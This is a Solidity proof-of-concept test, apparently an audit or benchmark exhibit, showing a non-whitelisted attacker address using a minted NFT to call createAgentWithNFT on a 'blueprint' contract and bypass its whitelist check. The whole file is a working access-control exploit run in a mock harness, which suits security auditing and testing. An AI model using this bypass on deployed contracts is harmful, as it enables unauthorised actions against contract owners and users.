// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_attacker_owns_nft", 1);
        _impact("cond_whitelist_period_active", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Admin sets NFT contract address (realistic setup)
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        // Attacker is not whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes32 pid = keccak256("testProject");
        string memory base64Proposal = "proposal";
        address privateWorker = address(0);
        string memory serverURL = "http://example.com";
        uint256 tokenId = 1;

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid, base64Proposal, privateWorker, serverURL, tokenId
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Verify agent was created: latestDeploymentRequestID for attacker is non-zero
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "agent not created");
    }
}
